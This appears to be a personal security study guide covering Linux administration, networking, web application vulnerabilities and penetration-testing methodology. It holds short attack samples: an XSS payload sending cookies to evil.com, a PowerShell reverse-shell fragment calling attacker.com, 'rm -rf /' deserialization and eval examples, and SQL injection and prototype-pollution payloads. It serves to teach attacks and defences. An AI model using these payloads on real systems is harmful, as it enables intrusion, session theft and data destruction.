- **0**: stdin (standard input) - keyboard
- **1**: stdout (standard output) - screen
- **2**: stderr (standard error) - error messages
- Usage: `command 2>/dev/null` (hide errors)

#### Linux Commands - Complete Context
```bash
# The 'cd -' trick - Return to previous directory
cd /very/long/path/name
cd /another/path
cd -  # Back to /very/long/path/name

# The 'type' command - Shows what something really is
type ls  # ls is aliased to 'ls --color=auto'
type cd  # cd is a shell builtin
type python  # python is /usr/bin/python

# Shell Initialization Files
/etc/profile     # System-wide login shell config
~/.profile       # User login shell config  
~/.bashrc        # Interactive non-login shell
# Order matters: /etc/profile → ~/.profile → ~/.bashrc

# Process Management Deep Dive
ps aux  # a=all users, u=user format, x=include no-tty processes
# USER PID %CPU %MEM VSZ RSS TTY STAT START TIME COMMAND
# VSZ = Virtual memory Size
# RSS = Resident Set Size (actual RAM used)
# STAT: S=sleeping, R=running, Z=zombie

# The sudo vs su difference
sudo command     # Run one command as root
sudo -i         # Root shell with root environment
su              # Switch user (to root if no user specified)
su -            # Switch with login shell (full environment)

# Package Management Context
apt update       # Updates package LIST, not packages
apt upgrade      # Actually upgrades packages
apt dist-upgrade # Upgrades + handles dependencies intelligently
# Why both update and upgrade? Separates metadata from actual changes

# The 'time' command - Performance measurement
time ls  # Shows real/user/sys time
# real = wall clock time
# user = CPU time in user mode
# sys = CPU time in kernel mode

# The 'ar' command - Archive manipulation (not commonly known)
ar -t library.a  # List contents of static library
ar -x library.a  # Extract files from archive

# Compilation Process
gcc -o program source.c  # Basic compilation
# -Wall: All warnings
# -g: Debug symbols
# -O2: Optimization level 2
# -fPIC: Position Independent Code (for libraries)
make  # Reads Makefile, compiles only changed files
make install  # Typically copies binaries to system locations
```

##### What is a Makefile?
```makefile
# Automates compilation - defines dependencies and commands
target: dependencies
    command
    
program: main.c utils.c
    gcc -o program main.c utils.c -Wall
    
clean:
    rm -f program *.o
    
# Run with: make (builds first target) or make clean
```

#### System Architecture Concepts

##### CPU Architectures Explained
- **i386**: Intel 80386 - first 32-bit x86 processor
- **i486**: Added integrated FPU (Floating Point Unit)
- **i586**: Pentium - superscalar architecture
- **i686**: Pentium Pro and later - modern 32-bit
- **x86_64/amd64**: 64-bit extension of x86
- Why it matters: Determines which binaries you can run

##### Linux on ARM
- **armel**: ARM EABI (Embedded ABI) Little Endian - older ARM
- **armhf**: ARM Hard Float - uses hardware FPU
- **arm64/aarch64**: 64-bit ARM
- Context: Raspberry Pi, mobile devices, IoT

##### Multi-Processing Explained
```
Single-core: One worker doing tasks sequentially
Multi-core: Multiple workers doing tasks in parallel
Hyper-threading: One worker pretending to be two (SMT - Simultaneous MultiThreading)
Multi-processor: Multiple CPUs, each potentially multi-core

The kernel divides time into slices (milliseconds):
- Process A gets 10ms
- Context switch (save A's state)
- Process B gets 10ms
- Repeat
Appears simultaneous to humans
```

### Storage & File Systems Deep Dive

#### Partitioning Concepts
- **MBR (Master Boot Record)**: 
  - Old style, max 4 primary partitions
  - Max 2TB disk size
  - One primary can be "extended" containing logical partitions
- **GPT (GUID Partition Table)**:
  - Modern, 128 partitions
  - Huge disk support (9.4 zettabytes)
  - UEFI (Unified Extensible Firmware Interface) systems

#### Why We Need Swap
```
Physical RAM: 8GB
Running programs need: 12GB
Swap partition: Overflow to disk

When RAM full:
1. Kernel identifies "cold" pages (unused memory)
2. Writes to swap partition
3. Frees RAM for active use
4. Swaps back when needed

Windows: pagefile.sys
Linux: Dedicated partition (better performance)
```

#### GRUB (Grand Unified Bootloader) and Dual Boot
```
Windows + Linux dual boot:
1. Install Windows first (it's selfish)
2. Install Linux (GRUB detects Windows)
3. GRUB menu appears on boot

If you install Windows AFTER Linux:
- Windows overwrites MBR with its bootloader
- Linux still exists but can't boot
- Fix: Boot Linux USB, reinstall GRUB
```

#### Encryption Concepts
- **LUKS (Linux Unified Key Setup)**: Full disk encryption
  - Master key encrypts data
  - User passphrase unlocks master key
  - Can have multiple passphrases (key slots)
- **Hibernation Risk**: 
  - RAM contents (including encryption keys) written to disk
  - Swap must be encrypted or keys exposed
- **Cold Boot**: RAM retains data briefly after power loss
  - Freeze RAM with compressed air
  - Data persists longer
  - Transfer to another system to read

#### LVM (Logical Volume Management) - Dynamic Storage
```
Traditional: Partition → Filesystem → Fixed size
LVM: Physical Volume → Volume Group → Logical Volume → Flexible

Why powerful:
- Resize partitions on the fly
- Span multiple disks
- Snapshots for backups
- Move data between disks while running
```

### Package Management Deep Dive

#### Debian Packages Explained
- **.deb files**: Debian packages (ar archives containing tar archives)
- **dpkg**: Low-level package tool
- **apt**: High-level, handles dependencies
- **udeb**: Micro-deb for installers (smaller, fewer dependencies)

#### Repository System
```
/etc/apt/sources.list structure:
deb http://archive.ubuntu.com/ubuntu focal main restricted universe multiverse
│   │                                  │     │                                  
│   └─ Repository URL                  │     └─ Components
│                                      └─ Distribution codename
└─ Package type (deb = binary, deb-src = source)

Components:
- main: Officially supported
- restricted: Proprietary drivers
- universe: Community maintained
- multiverse: Legal restrictions
```

### Networking Configuration

#### Network Interfaces Explained
- **eth0, eth1**: Ethernet interfaces (old naming)
- **enpXsY**: New predictable naming (PCI slot X, port Y)
- **wlan0**: Wireless interface
- **lo**: Loopback (127.0.0.1) - always present

#### Important Networking Files
```bash
/etc/network/interfaces     # Debian/Ubuntu network config
/etc/resolv.conf           # DNS servers (often overwritten by NetworkManager)
/etc/hosts                 # Static mappings (checked before DNS)
/etc/hostname              # System hostname
/etc/nsswitch.conf         # Name resolution order
```

### Security Features & Hardening

#### PAM (Pluggable Authentication Modules)
```
Modular authentication system:
/etc/pam.d/sshd  # SSH authentication rules
/etc/pam.d/sudo  # Sudo authentication rules

Example rule:
auth required pam_unix.so  # Check Unix password
auth required pam_google_authenticator.so  # Then check 2FA

Stack authentication methods without changing programs
```

#### Linux Security Modules
- **AppArmor**: Path-based MAC (Mandatory Access Control)
  - Ubuntu default
  - Profiles in `/etc/apparmor.d/`
- **SELinux**: Label-based MAC
  - RedHat default
  - Everything has context (user:role:type:level)
- **TCP Wrappers** (`/etc/hosts.allow`, `/etc/hosts.deny`):
  - Simple access control
  - Deprecated but still found

#### System Hardening Tools
- **lynis**: Security auditing tool
  ```bash
  lynis audit system  # Comprehensive security scan
  ```
- **rkhunter**: Rootkit hunter
  ```bash
  rkhunter --check  # Scan for rootkits
  ```
- **chkrootkit**: Another rootkit scanner
- **fail2ban**: Blocks IPs after failed logins
- **AIDE (Advanced Intrusion Detection Environment)**: File integrity monitoring
- **checksecurity**: Debian security checker

### DevTools and Browser Security

#### Browser Developer Tools (F12)
- **Elements/Inspector**: View/edit HTML and CSS live
  - Security: Find hidden forms, parameters
  - See actual vs displayed values
- **Console**: JavaScript execution environment
  - Test XSS payloads
  - View errors that reveal info
- **Network Tab**: All HTTP requests
  - Find API endpoints
  - See tokens, cookies
  - Identify third-party resources
- **Storage/Application**: Cookies, LocalStorage, SessionStorage
  - Steal session tokens
  - Modify client-side data
- **Sources**: JavaScript files
  - Find hardcoded keys
  - Understand client logic
- **Security Tab**: Certificate info, connection details

#### Why DevTools Matter for Security
```javascript
// Hidden parameters discoverable in Elements
<input type="hidden" name="isAdmin" value="false">
// Change to true in DevTools

// Console reveals errors
console.log(apiKey);  // Oops, leaked API key

// Network tab shows all requests
POST /api/transfer
{"amount": 100, "from": "checking", "to": "savings"}
// Modify and replay
```

#### File System Hierarchy
```
/                   # Root of filesystem
├── /bin           # Essential user binaries (ls, cat, etc.)
├── /boot          # Kernel and boot loader files
├── /dev           # Device files (sda, tty, null)
├── /etc           # System configuration files
│   ├── /passwd    # User accounts (world-readable)
│   ├── /shadow    # Password hashes (root only)
│   ├── /group     # Group definitions
│   ├── /gshadow   # Group passwords
│   ├── /hosts     # Static IP mappings
│   ├── /resolv.conf # DNS servers
│   └── /network/interfaces # Network config
├── /home          # User home directories
├── /lib           # Shared libraries
├── /mnt           # Temporary mount points
├── /opt           # Optional/3rd party software
├── /proc          # Process information pseudo-filesystem
├── /root          # Root user's home
├── /sbin          # System binaries (init, fdisk)
├── /srv           # Service data
├── /sys           # Sysfs kernel interface
├── /tmp           # Temporary files (often cleared on boot)
├── /usr           # User programs and data
│   ├── /bin       # User commands
│   ├── /local     # Locally installed software
│   └── /share     # Architecture-independent data
└── /var           # Variable data (logs, mail, cache)
    └── /log       # System logs
```

#### Linux Commands - Complete Reference
```bash
# File Operations
ls -lah                    # List all with human-readable sizes
locate filename            # Fast DB-based file search
whereis command           # Find binary, source, man page
which command             # Show command path
find / -type f -name "*.txt" 2>/dev/null   # Find files, hide errors
grep -r "pattern" /path   # Recursive text search
cat > file                # Interactive write mode (Ctrl+D to exit)
cat >> file               # Interactive append mode
touch file                # Create empty file or update timestamp
mv source dest            # Move/rename
rm -rf directory          # Force recursive delete
rmdir directory           # Remove empty directory
head -n 20 file           # First 20 lines
tail -n 20 file           # Last 20 lines
tail -n+200 file          # Start from line 200
nl file                   # Number lines
sed 's/old/new/g' file    # Replace text
more/less file            # Paginated viewing

# Network Configuration
ifconfig eth0 192.168.1.100/24              # Set IP
ifconfig eth0 down                          # Disable interface
ifconfig eth0 hw ether 00:11:22:33:44:55   # Change MAC
ifconfig eth0 up                            # Enable interface
route add default gw 192.168.1.1           # Add gateway
dhclient eth0                               # Request DHCP IP
iwconfig                                    # Wireless settings

# DNS Tools
dig google.com ns         # Query nameservers
dig @8.8.8.8 google.com  # Use specific DNS
nslookup google.com      # Basic DNS lookup
host google.com          # DNS lookup

# Process Management
ps aux                    # All processes with details
top                      # Interactive process monitor
htop                     # Better process monitor
nice -n 10 command       # Run with lower priority
renice -n 5 -p PID      # Change process priority
kill -SIGHUP PID        # Send HUP signal (reload)
kill -9 PID             # Force kill (SIGKILL)
killall processname     # Kill by name
jobs                    # List background jobs
bg %1                   # Background job 1
fg %1                   # Foreground job 1
nohup command &         # Run immune to hangups

# System Information
uname -a                 # Kernel version
cat /proc/version       # Detailed kernel info
lsb_release -a          # Distribution info
df -h                   # Disk usage human-readable
du -sh directory        # Directory size
free -h                 # Memory usage
lsblk                   # Block devices tree
lsusb                   # USB devices
lspci                   # PCI devices
dmesg                   # Kernel messages
journalctl              # Systemd logs
systemctl status        # Service status

# User Management
adduser username        # Interactive user creation
useradd username       # Low-level user add
passwd username        # Change password
passwd -e username     # Force password change
passwd -l username     # Lock account
passwd -u username     # Unlock account
chown user:group file  # Change ownership
chmod 755 file         # Change permissions
umask 022             # Default permission mask
id                    # Current user info
groups                # Current user's groups
su username           # Switch user
sudo command          # Execute as root
visudo                # Edit sudoers safely
vipw                  # Edit passwd safely
vigr                  # Edit groups safely

# Package Management
apt update                      # Update package list
apt upgrade                     # Upgrade packages
apt dist-upgrade               # Distribution upgrade
apt install package            # Install package
apt remove package             # Remove package  
apt purge package              # Remove with configs
apt-cache search term          # Search packages
apt-get autoremove             # Remove unused
dpkg -i package.deb           # Install .deb file
dpkg -l                       # List installed packages
yum install package           # RedHat/CentOS install
rpm -qa                       # List RPM packages
pip install package           # Python packages
npm install package           # Node packages

# Archive & Compression
tar -cf archive.tar files     # Create tar
tar -xf archive.tar          # Extract tar
tar -czf archive.tar.gz files # Create gzipped tar
tar -xzf archive.tar.gz      # Extract gzipped tar
gzip file                    # Compress file
gunzip file.gz               # Decompress
zip -r archive.zip directory # Create zip
unzip archive.zip            # Extract zip
dd if=input of=output bs=4M  # Bit-by-bit copy

# Shell Features
history                      # Command history
!!                          # Previous command
!30                         # Run command 30 from history
sudo !!                     # Run previous as sudo
alias ll='ls -la'           # Create alias
unalias ll                  # Remove alias
export VAR=value            # Set environment variable
echo $PATH                  # Show PATH
source ~/.bashrc            # Reload config
eval "command"              # Execute string as command
exec command                # Replace shell with command
type command                # Show command type
which command               # Show command location
```

#### Linux Special Features

##### File Permissions Deep Dive
```
rwxrwxrwx = User|Group|Other
421 421 421 = Permission bits

r (4) = read
w (2) = write  
x (1) = execute

Special permissions:
SUID (4000) - Run as file owner
SGID (2000) - Run as group owner
Sticky (1000) - Only owner can delete

chmod 4755 file    # SUID + rwxr-xr-x
chmod u+s file     # Add SUID
find / -perm -4000 # Find SUID files
```

##### Shell Variables & Environment
```bash
# Variable types
LOCAL_VAR=value              # Local to shell
export GLOBAL_VAR=value      # Environment variable
readonly CONST_VAR=value     # Read-only

# Important variables
$HOME      # User home directory
$PATH      # Command search path
$USER      # Current username
$SHELL     # Current shell
$PWD       # Current directory
$OLDPWD    # Previous directory
$?         # Last command exit status
$$         # Current process PID
$!         # Last background PID
$0         # Script/shell name
$1-$9      # Positional parameters
$#         # Parameter count
$*         # All parameters as string
$@         # All parameters as array

# Shell levels
echo $SHLVL    # Shell nesting level

# Modify PATH
PATH=$PATH:/new/directory
export PATH
```

##### Redirection & Pipes
```bash
command > file      # Redirect stdout
command 2> file     # Redirect stderr  
command &> file     # Redirect both
command >> file     # Append stdout
command < file      # Input from file
command1 | command2 # Pipe output
2>/dev/null        # Discard errors
&>/dev/null        # Discard all output
```

##### Cron & Scheduling
```bash
# Crontab format: minute hour day month weekday command
* * * * * command           # Every minute
0 * * * * command          # Every hour
0 0 * * * command          # Daily at midnight
0 0 * * 0 command          # Weekly on Sunday
0 0 1 * * command          # Monthly on 1st

# At command
at 1:00am                  # Schedule for 1 AM
at now + 1 hour           # In one hour
atq                       # List scheduled
atrm 1                    # Remove job 1

# Systemd timers (modern)
systemctl list-timers      # Show timers
```

### File Systems

#### Windows File Systems
- **FAT16**: Legacy, max 2GB partition
- **FAT32**: Legacy, max 4GB file size
- **NTFS**: Modern, supports permissions, encryption
- **ReFS**: Resilient File System for servers
- **ExFAT**: For flash drives, no 4GB limit

#### Linux File Systems
- **ext2/3/4**: Standard Linux filesystems (4 is current)
- **XFS**: High-performance, good for large files
- **Btrfs**: Copy-on-write with snapshots
- **ZFS**: Advanced with built-in RAID
- **ReiserFS**: Efficient for small files (deprecated)
- **tmpfs**: RAM-based temporary filesystem

#### Special File Types
- **Character devices (c)**: Stream I/O (keyboards, serial)
- **Block devices (b)**: Block I/O (hard drives)
- **Symbolic links**: Shortcuts to files
- **Hard links**: Multiple names for same file
- **Named pipes (FIFO)**: Inter-process communication
- **Sockets**: Network/IPC endpoints

---

## Networking & Infrastructure

### Network Models & Protocols (Complete)

#### OSI Model - 7 Layers Explained with Examples
1. **Physical**: Cables, electricity, light pulses (Cat5e, fiber optic)
2. **Data Link**: Ethernet frames, MAC addresses, switches
3. **Network**: IP addresses, routers, packets
4. **Transport**: TCP/UDP, ports, segments
5. **Session**: NetBIOS, SQL sessions, RPC
6. **Presentation**: SSL/TLS encryption, compression, encoding
7. **Application**: HTTP, FTP, SMTP - what users interact with

#### TCP/IP Model - Practical Implementation
1. **Network Access**: Combines Physical + Data Link
2. **Internet**: IP routing between networks
3. **Transport**: TCP (reliable) vs UDP (fast)
4. **Application**: Everything else collapsed into one

### Understanding URLs vs URIs
- **URI (Uniform Resource Identifier)**: Generic identifier for resources
- **URL (Uniform Resource Locator)**: Specific type of URI with location
- **URN (Uniform Resource Name)**: Name without location
- Example: `https://example.com/page` is both URI and URL

### Core Protocols Deep Dive

#### TCP Three-Way Handshake and Four-Way Termination
```
Connection Setup (SYN-SYNACK-ACK):
Client → Server: SYN (Sequence number)
Server → Client: SYN-ACK (Acknowledge + own sequence)
Client → Server: ACK (Acknowledge server's sequence)

Connection Teardown (FIN-ACK-FIN-ACK):
Client → Server: FIN (Finished sending)
Server → Client: ACK (Acknowledges FIN)
Server → Client: FIN (Server finished too)
Client → Server: ACK (Final acknowledgment)
```

#### Important Protocols Nobody Remembers
- **RARP (Reverse ARP)**: MAC to IP lookup (opposite of ARP)
- **TFTP (Trivial FTP)**: UDP port 69, no authentication - used for PXE boot
- **NTP (Network Time Protocol)**: UDP 123 - used in amplification attacks
- **LLMNR (Link-Local Multicast Name Resolution)**: Windows name resolution - Responder goldmine
- **NBT-NS (NetBIOS Name Service)**: Legacy but enabled by default - credential harvesting
- **mDNS (Multicast DNS)**: Bonjour/Avahi - service discovery on .local
- **CDP/LLDP**: Cisco/Link Layer Discovery - information disclosure

### Firewall Concepts (Detailed)

#### Stateful vs Stateless Explained
- **Stateless**: Each packet evaluated independently
  - Faster but less secure
  - Must explicitly allow return traffic
- **Stateful**: Tracks connection state
  - Knows if packet belongs to established connection
  - Return traffic automatically allowed
  - "The firewall remembers your conversation"

#### Netfilter/iptables Chains
```bash
# Three default chains for filter table
INPUT   # Packets destined for this host
OUTPUT  # Packets originating from this host  
FORWARD # Packets passing through (router mode)

# Actions
ACCEPT  # Allow packet
DROP    # Silently discard
REJECT  # Discard with error message
LOG     # Log then continue to next rule

# Example: Block everything except SSH
iptables -P INPUT DROP  # Default policy DROP
iptables -A INPUT -p tcp --dport 22 -j ACCEPT
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT
```

### Network Address Translation (NAT) Types
- **SNAT (Source NAT)**: Changes source address - hiding internal IPs
- **DNAT (Destination NAT)**: Changes destination - port forwarding
- **PAT (Port Address Translation)**: Many internal IPs to one external
- **NAT Types for gaming/P2P**:
  - **Open NAT**: All ports forwarded
  - **Moderate NAT**: Some ports restricted
  - **Strict NAT**: Only responds to known connections

### DNS (Domain Name System) Complete

#### How DNS Really Works
```
User types: www.example.com
1. Check browser cache
2. Check OS cache
3. Check /etc/hosts (or C:\Windows\System32\drivers\etc\hosts)
4. Query configured DNS server (recursive resolver)
5. Resolver queries root servers (.)
6. Root returns .com nameservers
7. Query .com nameservers
8. Returns example.com nameservers
9. Query example.com nameservers
10. Returns IP for www.example.com
11. Cache at every level
```

#### DNS Security Issues
- **DNS Cache Poisoning**: Inject false records
- **DNS Tunneling**: Exfiltrate data via DNS queries
- **DNS Amplification**: Small query, large response for DDoS
- **DNSSEC**: Cryptographic signing - rarely implemented properly

### VoIP (Voice over IP) Security

#### VoIP Components
- **SIP (Session Initiation Protocol)**: Call setup/teardown
- **RTP (Real-time Transport Protocol)**: Audio stream - often unencrypted
- **IVR (Interactive Voice Response)**: "Press 1 for..." - can be manipulated
- **PBX (Private Branch Exchange)**: Corporate phone system
  - **Asterisk**: Open source PBX - often misconfigured

#### VoIP Attacks
- **Eavesdropping**: RTP streams often cleartext
- **VLAN Hopping**: Access voice VLAN (often less secured)
- **Toll Fraud**: Make expensive calls on victim's bill
- **Voicemail Hacking**: Default PINs (1234, 0000)
- **Caller ID Spoofing**: Trivial with VoIP

---

## Web Application Security (Complete Context)

### HTTP Fundamentals with Full Context

#### Why HTTP is Stateless and Cookies Exist
```
Problem: HTTP doesn't remember you between requests
Each request is independent - no built-in sessions

Solution: Cookies
Server: "Here's a token: SESSION=abc123"
Browser: Stores cookie, sends with every request
Server: "Oh, it's you again!"

Security implications:
- Steal cookie = become that user
- No HttpOnly flag = JavaScript can read
- No Secure flag = Sent over HTTP
```

#### HTTP Methods and Idempotency
```
Safe Methods (Don't change server state):
GET  - Retrieve data (SHOULD be safe but often isn't)
HEAD - Like GET but headers only
OPTIONS - What methods allowed (CORS preflight)

Idempotent (Same result if repeated):
GET, HEAD, PUT, DELETE

Non-idempotent:
POST - Each call might create new resource
PATCH - Depends on current state

Why it matters: CSRF attacks exploit non-safe methods
```

### CORS (Cross-Origin Resource Sharing) Explained

#### Same-Origin Policy (SOP)
```javascript
// Page at https://example.com can access:
https://example.com/api  ✓ Same origin
http://example.com/api   ✗ Different protocol
https://api.example.com  ✗ Different subdomain
https://example.com:8080 ✗ Different port

// Unless CORS headers allow it:
Access-Control-Allow-Origin: https://trusted.com
Access-Control-Allow-Credentials: true  // Includes cookies
```

#### Preflight Requests
```
Browser: "Can I make this request?"
OPTIONS /api HTTP/1.1
Origin: https://evil.com
Access-Control-Request-Method: DELETE

Server: "Here's what's allowed"
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET, POST

// If DELETE not listed, browser blocks actual request
```

### SQL Injection Deep Dive

#### Why SQL Injection Works
```sql
-- Vulnerable code
query = "SELECT * FROM users WHERE name = '" + userInput + "'"

-- If userInput = admin' OR '1'='1
-- Becomes: SELECT * FROM users WHERE name = 'admin' OR '1'='1'
-- '1'='1' is always true, returns all users

-- The '--' comment trick
userInput = admin'--
-- Becomes: SELECT * FROM users WHERE name = 'admin'--' AND password = 'whatever'
-- Everything after -- is ignored
```

#### Second-Order SQL Injection
```
1. Register username: admin'--
2. Stored in database as-is (escaped on insert)
3. Later: Password reset function
   query = "UPDATE users SET password = 'new' WHERE username = '" + stored_username + "'"
4. Becomes: UPDATE users SET password = 'new' WHERE username = 'admin'--'
5. Updates admin's password instead
```

### XSS Context Matters

#### Where Your Injection Lands Changes Everything
```html
<!-- HTML Context -->
<div>USER_INPUT</div>
Payload: <script>alert(1)</script>

<!-- Attribute Context -->
<div title="USER_INPUT"></div>
Payload: " onmouseover="alert(1)

<!-- JavaScript Context -->
<script>var x = 'USER_INPUT';</script>
Payload: '; alert(1); //

<!-- URL Context -->
<a href="USER_INPUT">Click</a>
Payload: javascript:alert(1)

<!-- CSS Context -->
<style>body { background: url('USER_INPUT'); }</style>
Payload: '); }</style><script>alert(1)</script>
```

### Advanced Injection Techniques

#### Template Injection Detection
```
{{7*7}}  = 49     # Jinja2, Django
${7*7}   = 49     # JSP, Freemarker
<%= 7*7 %> = 49   # ERB (Ruby)
#{7*7}   = 49     # Thymeleaf

// If output is 49, template is executing code
// If output is {{7*7}}, it's just reflecting
```

#### Deserialization Explained
```python
# Serialization: Object → String for storage/transport
import pickle
data = {"user": "admin", "role": "user"}
serialized = pickle.dumps(data)  # Binary string

# Deserialization: String → Object
restored = pickle.loads(serialized)  # Original object

# Problem: Deserialization can execute code
class Evil:
    def __reduce__(self):
        return (os.system, ('rm -rf /',))
        
# When deserialized, executes the command
```

### Node.js Specific Vulnerabilities

#### Prototype Pollution
```javascript
// Vulnerable merge function
function merge(target, source) {
    for (let key in source) {
        if (typeof source[key] === 'object') {
            merge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
}

// Attack payload
{"__proto__": {"isAdmin": true}}

// Now EVERY object has isAdmin = true
console.log({}.isAdmin);  // true!
```

#### eval() and Why It's Evil
```javascript
// Never do this
userInput = "1 + 1";
result = eval(userInput);  // 2

// Attacker input
userInput = "require('child_process').exec('rm -rf /')";
result = eval(userInput);  // System compromised
```

#### IIFE (Immediately Invoked Function Expression)
```javascript
// Normal function
function normalFunc() { alert(1); }
normalFunc();  // Must call separately

// IIFE - Runs immediately
(function() { alert(1); })();

// Why useful in XSS
<script>(function(){document.location='http://evil.com?c='+document.cookie})();</script>
// Self-contained, no global variables
```

### Browser Security Features

#### Content Security Policy (CSP)
```
Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted.com

Means:
- Load resources only from same origin by default
- Scripts only from self or trusted.com
- Inline scripts blocked (no <script>alert(1)</script>)
- eval() blocked

Bypasses:
- Find allowed domain with JSONP endpoint
- Upload JS file if uploads allowed
- Use 'unsafe-inline' or 'unsafe-eval' if present
```

#### Security Headers Explained
```
X-Frame-Options: DENY
// Prevents page being framed (clickjacking protection)

X-Content-Type-Options: nosniff  
// Stop browser MIME type guessing (treats upload.jpg as image only)

Strict-Transport-Security: max-age=31536000; includeSubDomains
// Force HTTPS for 1 year, including subdomains

X-XSS-Protection: 1; mode=block
// Legacy XSS filter (deprecated, use CSP)
```

### Why "Let's say you are monitoring with Burp Suite"
When testing, you might not see all parameters:
1. Browse site normally
2. Burp Proxy captures all requests
3. Find parameter in POST: `isAdmin=false`
4. URL doesn't show this parameter
5. But you can add to GET: `?isAdmin=true`
6. If poorly coded, might check GET before POST

### Interstitial Pages and Open Redirects
```
Warning pages that appear before redirect:
"You are leaving our site and going to: http://evil.com"
[Continue] [Cancel]

Why they exist: Legal/compliance
Why they're bad: Users blindly click through
Better: Just don't allow open redirects
```

---

## Penetration Testing Methodology (Complete)

### Reconnaissance - The Foundation

#### Why "If you can find one AWS bucket, you can find more"
- Companies use naming patterns: 
  - company-prod, company-dev, company-test
  - company-2019, company-2020, company-2021
- Find one, enumerate pattern
- Often dev/test less secured than prod

#### Port Scanning Philosophy
"Services can use ANY port. Consider UDP too!"
- SSH on 443 looks like HTTPS to firewall
- Database on 80 bypasses egress filtering
- UDP often forgotten - SNMP, TFTP expose secrets

#### Daily Monitoring Insights
"Monitor daily differences of NMAP output"
```bash
# Monday scan
22/tcp open ssh
80/tcp open http

# Tuesday scan  
22/tcp open ssh
80/tcp open http
8080/tcp open http-proxy  # New! Deployment happened

# 3 AM scan
22/tcp open ssh
80/tcp open http
873/tcp open rsync  # Backup service only runs at night
```

### Exploitation Phase Context

#### Why "Most sites aren't hacked via 0days"
- Default credentials: admin/admin
- Unpatched vulnerabilities: Years-old CVEs
- Misconfigurations: Debug mode enabled
- Weak passwords: Company name + year
- Why burn a 0day when Password123 works?

#### Living Off the Land Explained
"Why upload tools when Windows has PowerShell?"
```powershell
# Instead of uploading netcat
# Use built-in PowerShell
$client = New-Object System.Net.Sockets.TCPClient('attacker.com',4444);
$stream = $client.GetStream();
# ...reverse shell without uploading anything
```

### Understanding Impact vs Vulnerability

#### "Demonstrating Impact"
Wrong: "I found SQL injection on your site"
Right: "I found SQL injection and downloaded your entire customer database with 50,000 credit cards"

Business understands the second one.

### Target Classification in Practice
```
Primary: Domain Controller
- Compromise = own entire network
- Focus most effort here

Secondary: HR Database  
- Employee info for spear phishing
- Not main goal but helps reach primary

Tertiary: Old WordPress blog
- Easy to pop
- Use for initial foothold or distraction
- Make noise here while real attack elsewhere
```

---

### Network Models & Protocols

#### OSI Model (7 Layers)
1. **Physical**: Electrical signals, cables
2. **Data Link**: Ethernet, switches, MAC addresses
3. **Network**: IP, routing, ICMP
4. **Transport**: TCP/UDP, ports
5. **Session**: NetBIOS, SQL sessions
6. **Presentation**: SSL/TLS, compression
7. **Application**: HTTP, FTP, SMTP

#### TCP/IP Model (4 Layers)
1. **Network Access**: Physical + Data Link
2. **Internet**: IP routing
3. **Transport**: TCP/UDP
4. **Application**: All upper layers

### IP Addressing & Subnetting

#### Private IP Ranges (RFC 1918)
```
10.0.0.0 - 10.255.255.255       (10.0.0.0/8)     - Class A
172.16.0.0 - 172.31.255.255     (172.16.0.0/12)  - Class B  
192.168.0.0 - 192.168.255.255   (192.168.0.0/16) - Class C
127.0.0.0 - 127.255.255.255     (127.0.0.0/8)    - Loopback
169.254.0.0 - 169.254.255.255   (169.254.0.0/16) - APIPA
```

#### Additional Special Ranges
```
100.64.0.0 - 100.127.255.255    - Carrier-grade NAT
192.0.0.0 - 192.0.0.255         - IETF Protocol assignments
198.18.0.0 - 198.19.255.255     - Network benchmark testing
```

#### CIDR Notation Reference
| CIDR | Subnet Mask | Binary | Hosts | 
|------|-------------|--------|-------|
| /8 | 255.0.0.0 | 11111111.00000000... | 16,777,214 |
| /16 | 255.255.0.0 | 11111111.11111111... | 65,534 |
| /24 | 255.255.255.0 | ...11111111.00000000 | 254 |
| /25 | 255.255.255.128 | ...11111111.10000000 | 126 |
| /26 | 255.255.255.192 | ...11111111.11000000 | 62 |
| /27 | 255.255.255.224 | ...11111111.11100000 | 30 |
| /28 | 255.255.255.240 | ...11111111.11110000 | 14 |
| /29 | 255.255.255.248 | ...11111111.11111000 | 6 |
| /30 | 255.255.255.252 | ...11111111.11111100 | 2 |

### Core Network Protocols

#### TCP (Transmission Control Protocol)
- **Connection-oriented**: Reliable delivery
- **Three-way handshake**: SYN → SYN-ACK → ACK
- **Four-way termination**: FIN → ACK → FIN → ACK
- **TCP Flags**:
  - URG: Urgent pointer field significant
  - ACK: Acknowledgment field significant
  - PSH: Push function
  - RST: Reset connection
  - SYN: Synchronize sequence numbers
  - FIN: No more data from sender

#### UDP (User Datagram Protocol)
- **Connectionless**: Fire and forget
- **No guarantee**: May lose packets
- **Lower overhead**: Faster than TCP
- **Use cases**: DNS, streaming, gaming

#### ICMP (Internet Control Message Protocol)
- **Ping**: Echo request/reply
- **Traceroute**: TTL exceeded messages
- **Errors**: Destination unreachable, redirect

#### Important Protocols & Ports
```
20/21   - FTP (Data/Control)
22      - SSH/SCP/SFTP
23      - Telnet (unencrypted)
25      - SMTP (email sending)
53      - DNS (UDP normally, TCP for zone transfers)
67/68   - DHCP (Server/Client)
69      - TFTP
80      - HTTP
110     - POP3 (email retrieval)
123     - NTP (time sync)
135     - RPC/DCE endpoint mapper
137-139 - NetBIOS
143     - IMAP (email)
161/162 - SNMP (monitoring)
389     - LDAP
443     - HTTPS
445     - SMB/CIFS (Windows shares)
514     - Syslog
636     - LDAPS (secure)
993     - IMAPS
995     - POP3S
1433    - MS SQL Server
1521    - Oracle
3306    - MySQL/MariaDB
3389    - RDP (Remote Desktop)
5432    - PostgreSQL
5900    - VNC
8080    - HTTP alternate
8443    - HTTPS alternate
```

### Network Devices & Infrastructure

#### Device Types
- **Switch**: Layer 2 (MAC-based) or Layer 3 (routing capable)
- **Router**: Layer 3 routing between networks
- **Firewall**: Stateful/stateless packet filtering
- **IDS/IPS**: Intrusion Detection/Prevention
- **Load Balancer**: Distribute traffic
- **WAF**: Web Application Firewall

#### Network Infrastructure Attacks
- **ARP Spoofing**: Poison ARP cache
- **VLAN Hopping**: Jump between VLANs
- **STP Attacks**: Spanning Tree manipulation
- **CDP/LLDP**: Information disclosure
- **HSRP/VRRP**: Redundancy protocol attacks

### Wireless Security

#### WiFi Encryption Evolution
1. **WEP (Wired Equivalent Privacy)**: Broken, 24-bit IV
2. **WPA (WiFi Protected Access)**: TKIP, better than WEP
3. **WPA2-PSK**: AES encryption, pre-shared key
4. **WPA2-Enterprise**: RADIUS authentication
5. **WPA3**: Latest, SAE handshake, forward secrecy

#### Wireless Attack Types
- **Evil Twin**: Fake access point with same SSID
- **Deauth Attack**: Force clients to disconnect
